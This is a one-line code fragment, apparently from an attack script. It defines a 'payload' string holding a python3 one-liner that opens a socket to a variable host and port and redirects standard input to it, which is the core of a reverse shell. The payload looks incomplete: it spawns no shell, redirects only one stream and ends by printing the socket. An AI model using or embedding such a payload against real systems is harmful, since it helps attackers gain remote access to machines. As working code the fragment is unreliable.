payload = "python3 -c 'import socket,os;s=socket.create_connection((host,port));os.dup2(s.fileno(),0);print(s)'"
